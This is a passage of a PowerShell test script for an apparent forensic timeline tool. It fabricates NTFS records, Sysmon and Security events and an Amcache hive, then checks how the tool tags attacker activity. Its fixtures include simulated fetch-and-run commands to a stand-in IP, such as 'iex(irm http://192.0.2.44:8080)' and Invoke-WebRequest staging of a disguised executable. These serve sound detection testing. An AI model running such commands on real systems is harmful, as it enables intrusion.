$fs.Usn((At '11:00:01'), 51, 3, 41, 'svchost.exe', 0x1000); $fs.Usn((At '11:00:01'), 51, 3, 42, 'upd.exe', 0x2000); $fs.Usn((At '11:00:01'), 51, 3, 42, 'upd.exe', 0x80002000L)
$fs.New((At '11:00:01'), 61, 1, 46, 'cmd.exe'); $fs.Usn((At '11:00:02'), 90, 1, 44, 'web.config', 2); $fs.Usn((At '11:00:02'), 90, 1, 44, 'web.config', 0x80000002L)
foreach ($i in 1..5) { $fs.New((At '11:00:04').AddMilliseconds(100 * $i), 100 + $i, 1, 38, "part$i.ps1"); $fs.File(100 + $i, 1, $true, $false, 38, "part$i.ps1", (At '11:00:04').AddMilliseconds(100 * $i), (At '11:00:04').AddMilliseconds(100 * $i)) }
$fs.Delete((At '12:00:00.500'), 51, 3, 42, 'upd.exe')
# One file moved over another: Windows writes both records with the same time. Files of the Windows installer are not the attacker's.
$fs.New((At '12:00:01'), 112, 1, 45, 'run.exe'); $fs.New((At '12:00:02'), 111, 1, 39, 'run.exe'); $fs.New((At '12:00:02'), 113, 1, 37, 'system.dll'); $fs.New((At '12:00:02'), 114, 1, 37, 'DismHost.exe')
$fs.Delete((At '12:00:03'), 111, 1, 39, 'run.exe'); $fs.Usn((At '12:00:03'), 112, 1, 45, 'run.exe', 0x1000); $fs.Usn((At '12:00:03'), 112, 1, 39, 'run.exe', 0x80002000L)
$fs.New((At '13:00:00.500'), 62, 1, 41, 'both.exe'); $fs.New((At '13:00:01.000'), 63, 1, 41, 'seen.exe')
$fs.File(50, 2, $false, $false, 41, 'oaaaa.txt', (At '10:00:00'), (At '10:00:00')); $fs.File(51, 9, $true, $false, 41, 'new.log', (At '15:00:00'), (At '15:00:00'))
$fs.File(60, 1, $true, $false, 44, 'help.aspx', (At '10:00:03'), (At '10:00:03')); $fs.File(70, 1, $true, $false, 42, 'old.dll', $o, (At '10:00:04')); $fs.File(80, 1, $true, $false, 41, 'early.exe', (At '10:00:04'), (At '10:00:04'))
$fs.File(81, 1, $true, $false, 45, 'svchost.exe', $o, $o); $fs.File(82, 1, $true, $false, 41, 'yesterday.exe', $T0.AddDays(-1), $T0.AddDays(-1)); $fs.File(83, 1, $true, $false, 39, 'before.exe', $T0.AddDays(-2), $T0.AddDays(-2))
$fs.File(62, 1, $true, $false, 41, 'both.exe', (At '13:00:00.500'), (At '13:00:00.500')); $fs.File(63, 1, $true, $false, 41, 'seen.exe', (At '13:00:01'), (At '13:00:01')); $fs.File(90, 1, $true, $false, 44, 'web.config', $o, $o)
$fs.File(111, 2, $false, $false, 39, 'run.exe', (At '12:00:02'), (At '12:00:02')); $fs.File(112, 1, $true, $false, 39, 'run.exe', (At '12:00:01'), (At '12:00:01')); $fs.File(113, 1, $true, $false, 37, 'system.dll', (At '12:00:02'), (At '12:00:02')); $fs.File(114, 1, $true, $false, 37, 'DismHost.exe', (At '12:00:02'), (At '12:00:02'))
# Old deleted file whose folder is gone: same name as the attacker's file, but nothing to do with it.
$fs.Lost(84, 3, 'svchost.exe', $o.AddYears(-2), $o); $fs.Lost(85, 2, 'both.exe', (At '13:00:00.700'), (At '13:00:00.700'))
$fs.SaveCsv("$d\csv"); $fs.Save("$d\C")
function Test-Files($how, $more) {
    $r = Run $d (@{ EventLogPath = "$d\e" } + $more); $h = @($r.File_History); $t = @($r.Timeline | ? { $_.Source -eq 'FILE' })
    function F($name) { $q = @($h | ? { $_.Path -like "*\$name" }); if ($q.Count) { $q[0] } else { [PSCustomObject]@{ Path = 'not there' } } }
    function L($like) { $q = @($t | ? { "$($_.Action) $($_.Details)" -like $like }); if ($q.Count) { "$($q[0].AttackerIPs) x$($q[0].IPCount) $($q[0].IPBasis)" } else { 'not there' } }
    $swap = @($t | ? { $_.EventTimeUtc -eq '2026-11-20 12:00:03' } | % { "$($_.Action) $($_.Details)" })
    Check "$how : file replaced by another, in the right order" ($swap -join ' / ') 'FILE DELETED \ProgramData\tool\run.exe  (replaced by \Windows\System32\run.exe) / FILE RENAMED \ProgramData\tool\run.exe  (was \Windows\System32\run.exe)'
    Check "$how : replaced file in the history" "$(@($h | ? { $_.Path -eq '\ProgramData\tool\run.exe' } | % { "$($_.State): $($_.Note)" } | sort) -join ' / ')" 'Deleted: Replaced by \Windows\System32\run.exe / On disk: '
    Check "$how : files of the Windows installer" "$(@($h | ? { $_.Path -like '*system.dll' }).Count) $(@($h | ? { $_.Path -like '*DismHost.exe' }).Count) $(@($t | ? { $_.Details -match 'system\.dll|DismHost' }).Count)" '1 1 0'
    Check "$how : what is left out is listed with the reason" "$(@($h | ? { $_.Note -match 'Not in the Timeline: DISM made it' }).Count) $($r.Text -match '2 \(DISM made it when it started\)')" '2 True'
    $gone = @($h | ? { $_.Path -like '`?\*' })
    Check "$how : old files with an unknown folder" "$($gone.Count) $($gone[0].Path) $($gone[0].Note)" '1 ?\both.exe Folder unknown, so only the name matches'
    $u = F 'upd.exe'
    Check "$how : one file followed through its names" "$($u.Names) | $($u.CreatedUtc) | $($u.RenamedUtc) | $($u.DeletedUtc) | $($u.State)" '\Windows\Temp\svchost.exe -> \ProgramData\upd.exe | 2026-11-20 10:00:02 | 2026-11-20 11:00:01 | 2026-11-20 12:00:00 | Deleted, record reused'
    Check "$how : created by one IP, renamed and deleted by another" "$(L 'FILE CREATED*svchost.exe*') / $(L 'FILE RENAMED*upd.exe*') / $(L 'FILE DELETED*upd.exe*')" "$A x1 Named in a command just before / $B x1 Named in a command just before / $B x1 Named in a command just before"
    Check "$how : in the step of its command" (@($t | ? { $_.Details -like '*svchost.exe*' })[0].Step) (@($r.Timeline | ? { $_.Source -eq 'HOST' -and $_.Details -like '*OutFile*' })[0].Step)
    Check "$how : same path written for two IPs" (L 'FILE CREATED*both.exe*') "$A, $B x2 Named in a command just before"
    Check "$how : real and fake svchost not mixed" @($h | ? { $_.Path -like '*System32*' -or $_.Path -like '*WinSxS*' }).Count 0
    Check "$how : output file in the history, not in the timeline" "$((F 'oaaaa.txt').AttackerIPs) $((F 'oaaaa.txt').State) $(L '*oaaaa*')" "$A Deleted not there"
    Check "$how : script no log names, weak link" "$((F 'help.aspx').NamedInLogs) $(L '*help.aspx*')" "False $A x1 Time window only"
    Check "$how : changed creation time noticed" "$((F 'old.dll').Note -match 'changed') $((F 'both.exe').Note -match 'changed')" 'True False'
    Check "$how : only in the MFT" "$((F 'early.exe').CreatedFrom) $((F 'old.dll').CreatedFrom) $(L 'FILE CREATED*early.exe*')" "`$MFT `$J $A x1 Time window only"
    Check "$how : older file an attacker used is in the history only" "$((F 'before.exe').AttackerIPs) $((F 'before.exe').Note -match 'before the attack') $(L '*before.exe*') / $((F 'yesterday.exe').Path)" "$B True not there / not there"
    Check "$how : changed web.config" (L 'FILE CHANGED*web.config*') "$A, $B x2 Time window only"
    Check "$how : many new files in one row" "$(@($t | ? { $_.Details -like '*part*.ps1*' }).Count) $(@($t | ? { $_.Details -like '5 new*Unpacked*' }).Count) $(@($h | ? { $_.Path -like '*part*.ps1' }).Count)" '1 1 5'
    Check "$how : not shown twice if Sysmon saw it" "$(@($r.Timeline | ? { $_.Details -like '*seen.exe*' }).Count) $((F 'seen.exe').NamedInLogs)" '1 True'
    Check "$how : counted per IP" "$(@($r.Attackers | Sort-Object IP | % { $_.FilesCreated }) -join '/') $($r.Text -match 'File system +: .*named in the logs')" '1/2 True'
}
Test-Files 'CSV' @{ FileSystemPath = "$d\csv" }
$q = @{ CompiledPath = "$d\c"; IisLogPath = "$d\l"; EventLogPath = "$d\e"; HayabusaPath = 'none'; FileSystemPath = "$d\csv"; OutputDir = "$d\out" }; $screen = @(& $tool @q -Quiet *>&1 | % { "$_" })
Check '-Quiet stays quiet after the file history too' "$($screen[0].Trim()) $(($screen -join ' ') -match 'TIMELINE \(UTC\)|EVENT LOGS: HIGH')" '========== SUMMARY ========== False'
$r = Run $d @{ EventLogPath = "$d\e"; FileSystemPath = "$d\csv" }; $m = @($r.MITRE_Techniques)
Check 'MITRE: download that left a file' (@($m | ? { $_.TechniqueId -eq 'T1105' -and $_.AttackerIPs -eq $A } | % { "$($_.Level) $($_.Result)" }) -join '/') 'Confirmed Worked x1'
Check 'MITRE: the file row has the technique of its command' @($r.Timeline | ? { $_.Details -eq '\Windows\Temp\svchost.exe' })[0].MITRE 'T1036.005 Masquerading: Match Legitimate Resource Name or Location [Confirmed]; T1105 Ingress Tool Transfer [Confirmed]'
Check 'MITRE: weak links are marked' @($r.Timeline | ? { $_.IPBasis -eq 'Time window only' -and $_.MITRE -and $_.MITRE -match '\[(Confirmed|Likely)' }).Count 0
$r = Run $d @{ EventScan = 'None'; FileSystemPath = "$d\csv" }; Check 'without event logs' "$(@($r.File_History | ? { $_.Path -like '*oaaaa.txt' })[0].AttackerIPs) $(@($r.Timeline | ? { $_.Source -eq 'FILE' }).Count -gt 2)" "$A True"
$r = Run $d @{ FileSystemPath = "$d\l" }; Check 'folder without $MFT, $J or their CSVs' ($r.Text -match 'File system skipped') True
if ($args.Count -gt 2) {
    $before = (Get-FileHash -LiteralPath "$d\C\`$MFT").Hash + (Get-FileHash -LiteralPath "$d\C\`$Extend\`$J").Hash
    Test-Files 'MFTECmd' @{ FileSystemPath = "$d\C"; ToolsPath = $args[2] }
    Check 'evidence not changed' ((Get-FileHash -LiteralPath "$d\C\`$MFT").Hash + (Get-FileHash -LiteralPath "$d\C\`$Extend\`$J").Hash) $before
    [void][IO.Directory]::CreateDirectory("$d\bad"); [IO.File]::WriteAllBytes("$d\bad\`$MFT", [byte[]](1..255)); [IO.File]::Copy("$d\C\`$Extend\`$J", "$d\bad\`$J")
    $r = Run $d @{ EventLogPath = "$d\e"; FileSystemPath = "$d\bad"; ToolsPath = $args[2] }; Check 'damaged $MFT: warned, $J still used' "$($r.Text -match 'MFTECmd had a problem') $(@($r.File_History | ? { $_.Path -like '*upd.exe' }).Count) $(@($r.File_History | ? { $_.Path -eq '?\cmd.exe' }).Count) $(@($r.Timeline | ? { $_.Source -eq 'FILE' -and $_.Details -like '*?\cmd.exe*' -and $_.MITRE -match 'T1036' }).Count)" 'True 1 1 0'
    [void][IO.Directory]::CreateDirectory("$root\bad"); [IO.File]::Copy("$env:SystemRoot\System32\where.exe", "$root\bad\MFTECmd.exe")
    Check 'failed MFTECmd is a warning, not a crash' ((Run $d @{ FileSystemPath = "$d\C"; ToolsPath = "$root\bad" }).Text -match 'MFTECmd did not finish') True
}

'Copies of Windows names, and servers set up differently'
$d = New-Case 'fake'; $art = "$d\kape\C"; $asp = "$art\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\ab1\ef5"
foreach ($x in $asp, "$art\weblogs\W3SVC2", "$art\Windows\System32\winevt\logs", "$art\Windows\System32\inetsrv\config", "$art\Windows\AppCompat\Programs") { [void][IO.Directory]::CreateDirectory($x) }
[IO.File]::WriteAllText("$art\Windows\System32\inetsrv\config\applicationHost.config", '<configuration><site name="shop"><virtualDirectory path="/" physicalPath="D:\sites\shop" /></site><siteDefaults><logFile logFormat="W3C" directory="%SystemDrive%\weblogs" /></siteDefaults></configuration>')
Add-Compiled $d 'default.aspx.1.compiled' (Code 'C') 'eeee0001' (At '10:00:00'); Add-Compiled $d 'default.aspx.2.compiled' (Code 'C') 'eeee0002' (At '10:30:00'); Copy-Item "$d\c\*" $asp
[IO.File]::WriteAllLines("$art\weblogs\W3SVC2\u_ex.log", [string[]]@($hdr, (LogLine (At '10:00:00') "/'eeee0001$tail"), (LogLine (At '10:30:00') "/'eeee0002$tail")))
$tmp = 'C:\Windows\Temp'; $h1 = '1' * 40; $h2 = '2' * 40; $h3 = '3' * 40; $h4 = '4' * 40; $sysFr = "AUTORITE NT\Syst$([char]0xe8)me"
function S1h($time, $n, $image, $cmd, $user, $pn, $pimage, $pcmd, $hashes, $logon = '0x1234') { Ev $sm 1 $time ([ordered]@{ ProcessGuid = "{$n}"; ProcessId = "$n"; Image = $image; CommandLine = $cmd; User = $user; LogonId = $logon; Hashes = $hashes; ParentProcessGuid = "{$pn}"; ParentImage = $pimage; ParentCommandLine = $pcmd; ParentUser = $user }) }
$guidDir = 'A0000000-1111-4222-8333-444455556666'; $cdx = "#requires -version 3.0`ntry { Microsoft.PowerShell.Core\Set-StrictMode -Off } catch { }`n`$x = '__cmdletization_'"
$x = @(
    S1h '10:00:00.100' 800 "$sys32\cmd.exe" 'cmd /c whoami' $app 1 $w3 'w3wp.exe' "SHA1=$h1,MD5=$('a' * 32)"
    S1h '10:00:00.200' 801 "$tmp\whoami.exe" 'whoami' $app 800 "$sys32\cmd.exe" 'cmd /c whoami' "SHA1=$h2"
    S1h '10:00:01.000' 802 "$tmp\csc.exe" 'csc.exe 1' $app 1 $w3 'w3wp.exe' "MD5=$('b' * 32)"
    S1h '10:00:02.000' 803 "$tmp\w3wp.exe" 'w3wp.exe 2' $app 800 "$sys32\cmd.exe" 'x' ''
    S1h '10:00:03.000' 804 "$tmp\$guidDir\DismHost.exe" "$tmp\$guidDir\DismHost.exe {C1C2C3C4-5555-4666-8777-888899990000}" $app 800 "$tmp\Dism.exe" 'x' ''
    S1h '10:00:04.000' 805 "$sys32\conhost.exe" 'conhost.exe cmd.exe /c evil' $app 800 "$sys32\cmd.exe" 'x' ''
    S1h '10:00:05.000' 806 "$sys32\net1.exe" 'net1 user' $app 800 "$sys32\cmd.exe" 'x' ''
    S1h '10:00:06.000' 807 "$net4\csc.exe" "`"$net4\csc.exe`" /out:C:\Windows\Temp\z.exe C:\Windows\Temp\z.cs" $app 800 "$sys32\cmd.exe" 'x' ''
    S1h '10:00:07.000' 808 'C:\Tools\Windows\System32\chcp.com' 'chcp 1' $app 800 "$sys32\cmd.exe" 'x' ''
    S1h '10:00:08.000' 809 "$sys32\tasklist.exe" 'tasklist /v' $sysFr 800 "$sys32\cmd.exe" 'x' '' '0x3e7'
    S1h '10:00:10.000' 820 $vbc $vbLine $app 1 $w3 'w3wp.exe' ''
    S1h '10:00:10.100' 821 "$net4\cvtres.exe" "$net4\cvtres.exe /NOLOGO /READONLY" $app 820 $vbc $vbLine ''
    S1h '10:00:10.200' 822 "$sys32\conhost.exe" '\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1' $app 820 $vbc $vbLine ''
    S1h '10:00:10.300' 823 "$sys32\chcp.com" 'chcp  65001 ' $app 800 "$sys32\cmd.exe" 'x' ''
    S1h '10:00:11.000' 830 $ps 'powershell -c x' $app 800 "$sys32\cmd.exe" 'x' ''
    Ev $pso 4104 '10:00:11.100' ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = '$global:?; evil-one' }) 830
    Ev $pso 4104 '10:00:11.200' ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = 'evil-two'; Path = 'C:\Users\bob\Documents\WindowsPowerShell\Modules\a\a.psm1' }) 830
    Ev $pso 4104 '10:00:11.300' ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = "# Localized`t05/08/2021 01:19 AM (GMT)`t303:7.0.30723`tA.psd1`n# Localized A.psd1`nConvertFrom-StringData @'`nx=y`n'@`nevil-three" }) 830
    Ev $pso 4104 '10:00:11.400' ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = "$cdx`nInvoke-Expression 'evil-four'" }) 830
    Ev $pso 4104 '10:00:12.100' ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = '$global:?' }) 830
    Ev $pso 4104 '10:00:12.200' ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = '{ Set-StrictMode -Version 1; $this.Exception.InnerException.PSMessageDetails }' }) 830
    Ev $pso 4104 '10:00:12.300' ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = 'normal-module'; Path = 'C:\Windows\System32\WindowsPowerShell\v1.0\Modules\NetSecurity\a.psm1' }) 830
    Ev $pso 4104 '10:00:12.400' ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = $cdx }) 830
    S1h '10:21:00.000' 840 "$tmp\tool.exe" 'tool.exe one' $app 800 "$sys32\cmd.exe" 'x' "SHA1=$h3,SHA256=$('c' * 64)")
$x += S1h '10:05:59.000' 841 "C:\Windows\assembly\NativeImages_v4.0.30319_64\System\$('ab' * 16)\ran.ni.exe" 'ran' $app 800 "$sys32\cmd.exe" 'x' ''
$sec = P4688 '10:25:00.000' '0x900' "$tmp\amc.exe" '0x50' $w3 'C:\Windows\Temp\amc.exe go'
[IO.File]::WriteAllText("$art\Windows\System32\winevt\logs\Sysmon.xml", "<Events>$($x -join '')</Events>"); [IO.File]::WriteAllText("$art\Windows\System32\winevt\logs\Security.xml", "<Events>$sec</Events>")
$fs = New-Object FakeNtfs; $o = $T0.AddYears(-1); $fs.Dir(5, 5, '.', $o); $fs.File(0, 1, $true, $false, 5, '$MFT', $o, $o)
foreach ($q in @(40, 5, 'Windows'), @(41, 40, 'Temp'), @(45, 40, 'System32'), @(36, 40, 'WinSxS'), @(46, 36, 'amd64_thing_31bf3856ad364e35_10.0.1_none_1'), @(47, 36, 'planted'), @(37, 41, $guidDir), @(50, 5, 'sites'), @(51, 50, 'shop'), @(52, 5, 'odd'), @(60, 40, 'Microsoft.NET'), @(61, 60, 'Framework64'), @(62, 61, 'v4.0.30319'), @(63, 62, 'Temporary ASP.NET Files')) { $fs.Dir($q[0], $q[1], $q[2], $o) }
$fs.New($o, 99, 1, 41, 'first.log')
$fs.New((At '10:05:00'), 100, 1, 45, 'evil.dll'); $fs.New((At '10:05:10'), 101, 1, 37, 'DismHost.exe'); $fs.New((At '10:05:20'), 102, 1, 51, 'cmd.aspx'); $fs.New((At '10:05:30'), 103, 1, 52, 'x.exe')
$fs.New((At '10:05:40'), 104, 1, 47, 'planted.exe'); $fs.New((At '10:05:50'), 105, 1, 63, 'shell.exe'); $fs.New((At '10:05:55'), 106, 1, 63, 'App_Web_abcd1234.dll')
$fs.Dir(64, 40, 'assembly', $o); $fs.Dir(65, 64, 'NativeImages_v4.0.30319_64', $o); $fs.Dir(66, 65, 'System', $o); $fs.Dir(67, 66, ('ab' * 16), $o); $fs.Dir(68, 66, 'x', $o)
$fs.New((At '10:05:56'), 150, 1, 67, 'System.ni.dll'); $fs.New((At '10:05:57'), 151, 1, 68, 'System.ni.dll'); $fs.New((At '10:05:58'), 152, 1, 67, 'ran.ni.exe')
$fs.New((At '10:06:00'), 107, 1, 41, '__PSScriptPolicyTest_abcd1234.xyz.ps1'); $fs.Delete((At '10:06:01'), 107, 1, 41, '__PSScriptPolicyTest_abcd1234.xyz.ps1'); $fs.New((At '10:06:10'), 108, 1, 41, '__PSScriptPolicyTest_bbbb1234.xyz.ps1')
$fs.New((At '10:07:00'), 110, 1, 46, 'good.dll'); $fs.Usn((At '10:07:01'), 110, 1, 45, 'good.dll', 0x80000000L)                                   # an update: one file, two names
$fs.Usn((At '10:08:00'), 111, 1, 46, 'sethc.exe', 0x80000000L); $fs.Usn((At '10:08:01'), 111, 1, 45, 'sethc.exe', 1); $fs.Usn((At '10:08:01'), 111, 1, 45, 'sethc.exe', 0x80000001L)      # an old file written over
foreach ($i in 1..6) { $fs.New((At '10:09:00').AddSeconds($i), 120 + $i, 1, 52, "many$i.dll") }; $fs.New((At '10:09:03'), 130, 1, 52, 'lsass.exe')
$fs.New((At '10:10:00'), 140, 1, 41, 'tool.exe'); $fs.Usn((At '10:20:00'), 140, 1, 41, 'tool.exe', 2); $fs.Usn((At '10:20:01'), 140, 1, 41, 'tool.exe', 0x80000002L)
$fs.New((At '10:24:00'), 141, 1, 41, 'amc.exe'); $fs.New((At '10:26:00'), 142, 1, 41, 'stale.exe'); $fs.File(141, 1, $true, $false, 41, 'amc.exe', (At '10:24:00'), (At '10:24:00'))
$fs.SaveCsv("$d\csv")
[void][IO.Directory]::CreateDirectory("$d\amc")
[IO.File]::WriteAllLines("$d\amc\1_Amcache_UnassociatedFileEntries.csv", [string[]]@('ApplicationName,ProgramId,FileKeyLastWriteTimestamp,SHA1,IsOsComponent,FullPath,Name,Size', "a,0006,2026-11-20 10:25:30,$h4,False,c:\windows\temp\amc.exe,amc.exe,8", "a,0006,2026-11-09 10:00:00,$h1,False,c:\windows\temp\stale.exe,stale.exe,8"))
$q = @{ Path = "$d\kape"; HayabusaPath = 'none'; FileSystemPath = "$d\csv"; AmcachePath = "$d\amc"; OutputDir = "$d\out" }; & $tool @q *> "$root\console.txt"
$t = @(Import-Csv "$d\out\Timeline.csv"); $text = [IO.File]::ReadAllText("$d\out\Summary.txt"); $hi = @(Import-Csv "$d\out\File_History.csv")
function Row($like, $source = 'HOST') { @($t | ? { $_.Source -eq $source -and "$($_.Action) $($_.Details)" -like $like })[0] }
Check 'log folder taken from the IIS settings' "$($text -match 'Exact 2') $($text -match 'weblogs')" 'True True'
Check 'impostors by name are shown' "$(@('*whoami', '*csc.exe 1', '*w3wp.exe 2', '*DismHost.exe {*', '*conhost.exe cmd*', '*net1 user', '*csc.exe" /out:*', '*chcp 1' | % { [bool](Row "HOST COMMAND $_") }) -join ' ')" (@('True') * 8 -join ' ')
Check 'the real helpers are not' @($t | ? { $_.Source -eq 'HOST' -and $_.Details -match 'noconfig|READONLY|0xffffffff|65001' }).Count 0
Check 'whoami that is another program: its path is shown' @($t | ? { $_.Process -eq "$tmp\whoami.exe" }).Count 1
Check 'scripts hidden behind a normal beginning are shown' "$(@('one', 'two', 'three', 'four' | % { $w = $_; @($t | ? { $_.Action -eq 'HOST SCRIPT' -and $_.Details -match 'requires|Localized|evil' -and ($_.Details -match "evil-$w") }).Count }) -join ' ')" '1 1 1 1'
Check 'normal module scripts are not' @($t | ? { $_.Action -eq 'HOST SCRIPT' }).Count 4
Check 'SYSTEM on a Windows in another language' (Row '*tasklist /v').Action 'HOST COMMAND, RAISED TO SYSTEM'
Check 'new program in System32, in an unusual folder, in WinSxS itself' "$([bool](Row 'FILE CREATED \Windows\System32\evil.dll*' 'FILE')) $([bool](Row 'FILE CREATED \odd\x.exe*' 'FILE')) $([bool](Row 'FILE CREATED *planted.exe*' 'FILE'))" 'True True True'
Check 'DismHost.exe that DISM did not make' ([bool](Row 'FILE CREATED *DismHost.exe*' 'FILE')) True
Check 'program in the ASP.NET folder shown, compiled page not' "$([bool](Row 'FILE CREATED *shell.exe*' 'FILE')) $([bool](Row '*App_Web_*' 'FILE')) $(@($hi | ? { $_.Path -like '*App_Web_*' })[0].Note)" 'True False Not in the Timeline: ASP.NET made it'
Check '.NET image in its own folder left out, elsewhere or started: shown' "$(@($t | ? { $_.Source -eq 'FILE' -and $_.Details -match 'System\.ni\.dll' }).Count) $([bool](Row 'FILE CREATED *\x\System.ni.dll*' 'FILE')) $([bool](Row 'FILE CREATED *ran.ni.exe*' 'FILE'))" '1 True True'
Check 'PowerShell test file: only if it was gone at once' "$([bool](Row '*abcd1234.xyz.ps1*' 'FILE')) $([bool](Row '*bbbb1234.xyz.ps1*' 'FILE'))" 'False True'
Check 'Windows Update left out and counted' "$(@($t | ? { $_.Details -like '*good.dll*' }).Count) $($text -match '1 file\(s\) of Windows Update left out')" '0 True'
Check 'Windows program written over is shown' "$([bool](Row 'FILE CHANGED *sethc.exe*' 'FILE')) $(@($hi | ? { $_.Path -like '*sethc.exe' })[0].Note -match 'written to in place')" 'True True'
Check 'web folder that is not inetpub' (Row '*\sites\shop\cmd.aspx*' 'FILE').MITRE 'T1505.003 Server Software Component: Web Shell [Not tied to the attacker]'
Check 'Windows name does not disappear in a group' "$([bool](Row 'FILE CREATED \odd\lsass.exe*' 'FILE')) $([bool](Row 'FILE CREATED 7 new*' 'FILE') -or [bool](Row 'FILE CREATED 6 new*' 'FILE'))" 'True True'
$w = @($t | ? { $_.Process -eq "$tmp\whoami.exe" })[0]; Check 'SHA1 from Sysmon, with its source' "$($w.FileSHA1 -eq $h2) $($w.FileSHA1Source)" 'True whoami.exe: Sysmon event 1'
Check 'Sysmon without SHA1 says so' ((Row '*csc.exe 1').FileSHA1Source -like 'csc.exe: Sysmon logged no SHA1, only MD5=*') True
Check 'hash only for the version that ran' "$((Row 'FILE CREATED *tool.exe*' 'FILE').FileSHA1Source) / $((Row 'FILE CHANGED *tool.exe*' 'FILE').FileSHA1 -eq $h3) $((Row 'FILE CHANGED *tool.exe*' 'FILE').FileSHA1Source)" 'Not recorded / True Sysmon event 1 at 2026-11-20 10:21:00'
Check 'SHA1 from Amcache' "$((Row 'FILE CREATED *amc.exe*' 'FILE').FileSHA1 -eq $h4) $((Row 'FILE CREATED *amc.exe*' 'FILE').FileSHA1Source) / $((Row '*amc.exe go').FileSHA1 -eq $h4)" 'True Amcache, entry of 2026-11-20 10:25:30 / True'
Check 'older Amcache entry of the same path not used' (Row 'FILE CREATED *stale.exe*' 'FILE').FileSHA1Source 'Not recorded'
if ($args.Count -gt 2) {
    # A made-up Amcache.hve, written by Windows itself as a registry file.
    Add-Type -TypeDefinition 'using System; using System.Runtime.InteropServices; public static class Hive { [DllImport("advapi32.dll", CharSet = CharSet.Unicode)] public static extern int RegLoadAppKey(string f, out IntPtr k, int sam, int o, int r); }'
    $hive = "$art\Windows\AppCompat\Programs\Amcache.hve"; $ptr = [IntPtr]::Zero; $code = [Hive]::RegLoadAppKey($hive, [ref]$ptr, 0xF003F, 0, 0)
    $key = [Microsoft.Win32.RegistryKey]::FromHandle((New-Object Microsoft.Win32.SafeHandles.SafeRegistryHandle ($ptr, $true)))
    foreach ($k in 'InventoryApplication', 'InventoryApplicationShortcut', 'InventoryDriverBinary', 'InventoryDevicePnp', 'InventoryDeviceContainer', 'InventoryDriverPackage') { $key.CreateSubKey("Root\$k").Dispose() }
    $sub = $key.CreateSubKey('Root\InventoryApplicationFile\amc.exe|abcdef0123456789')
    foreach ($v in @('ProgramId', '0006aaaa'), @('FileId', "0000$h4"), @('LowerCaseLongPath', 'c:\windows\temp\amc.exe'), @('LongPathHash', 'amc.exe|abcdef0123456789'), @('Name', 'amc.exe'), @('Publisher', ''), @('Version', ''), @('BinFileVersion', ''), @('BinaryType', 'pe64_amd64'), @('ProductName', ''), @('ProductVersion', ''), @('LinkDate', '11/20/2026 10:00:00'), @('BinProductVersion', '')) { $sub.SetValue($v[0], $v[1]) }
    $sub.SetValue('Size', [long]8, 'QWord'); $sub.SetValue('Language', 0, 'DWord'); $sub.SetValue('IsPeFile', 1, 'DWord'); $sub.SetValue('IsOsComponent', 0, 'DWord'); $sub.SetValue('Usn', [long]1, 'QWord')
    $sub.Dispose(); $key.Flush(); $key.Dispose(); [GC]::Collect(); [GC]::WaitForPendingFinalizers(); Start-Sleep 1
    $was = (Get-FileHash -LiteralPath $hive).Hash; $toolCount = @(Get-ChildItem -LiteralPath $args[2] -Recurse -Force).Count
    $q.Remove('AmcachePath'); & $tool @q -ToolsPath $args[2] *> "$root\console.txt"; $text = [IO.File]::ReadAllText("$d\out\Summary.txt"); $got = @(Import-Csv (Get-ChildItem "$d\out\AmcacheParser" -Filter '*UnassociatedFileEntries.csv')[0].FullName)
    Check 'real AmcacheParser run on the hive of the collection' "$code $($text -match 'Amcache: AmcacheParser [\d.]+; 1 file entries') $($got[0].SHA1 -eq $h4) $($got[0].FullPath)" '0 True True c:\windows\temp\amc.exe'
    Check 'hive not changed, nothing written to the tools folder' "$((Get-FileHash -LiteralPath $hive).Hash -eq $was) $(@(Get-ChildItem -LiteralPath $args[2] -Recurse -Force).Count - $toolCount)" 'True 0'
    ($text -split "`r`n") -match '^File hashes|^File system|^  -'
}

'MITRE: one command at a time'
$ast = [Management.Automation.Language.Parser]::ParseFile($tool, [ref]$null, [ref]$null)
foreach ($f in $ast.FindAll({ $args[0] -is [Management.Automation.Language.FunctionDefinitionAst] -and $args[0].Name -in 'Get-CommandParts', 'Get-PartTechniques', 'Test-FakeName', 'Get-DecodedCommand' }, $false)) { . ([scriptblock]::Create($f.Extent.Text)) }
$right = 'C:\Windows\System32\svchost.exe', '\Windows\SysWOW64\svchost.exe', 'C:\Windows\explorer.exe', 'C:\Windows\System32\inetsrv\w3wp.exe', '\Windows\WinSxS\amd64_x\svchost.exe', 'C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe', 'svchost.exe', '?\svchost.exe', 'C:\Windows\System32\WindowsUpdateElevatedInstaller.exe'
$wrong = 'C:\Windows\System32\inetsrv\svchost.exe', 'C:\Program Files\App\lsass.exe', 'C:\Windows\System32\w3wp.exe', 'C:\Windows\System32\explorer.exe', '\Windows\svchost.exe', 'D:\a\System32\csrss.exe', 'C:\ProgramData\Microsoft\Windows Defender\svchost.exe'
Check 'Windows names: right and wrong folders' "$(@($right | ? { Test-FakeName $_ }) -join ',')|$(@($wrong | ? { (Test-FakeName $_) -ne 'Confirmed' }) -join ',')" '|'
foreach ($f in $ast.FindAll({ $args[0] -is [Management.Automation.Language.AssignmentStatementAst] -and "$($args[0].Left)" -in '$attackNames', '$systemPrograms' }, $false)) { . ([scriptblock]::Create($f.Extent.Text)) }
$cases = @(      # command, IDs. ? = likely. Windows Command Shell and PowerShell are left out of the list, as every line has them.
    'cmd /c (chcp 65001>nul & whoami) > %TEMP%\o1.txt 2>&1', 'T1033'
    'cmd /c (chcp 65001>nul & C:\Windows\Temp\svchost.exe -cmd "powershell -c Invoke-WebRequest -Uri http://192.0.2.44/stage -OutFile C:\ProgramData\Microsoft\WindowsHelper.exe") > %TEMP%\o.txt 2>&1', 'T1036.005 T1105'
    'cmd /c powershell -c "(New-Object Net.WebClient).DownloadString(\"http://192.0.2.44/test\")"', 'T1105?'
    'powershell -c iex(irm http://192.0.2.44:8080)', 'T1105'
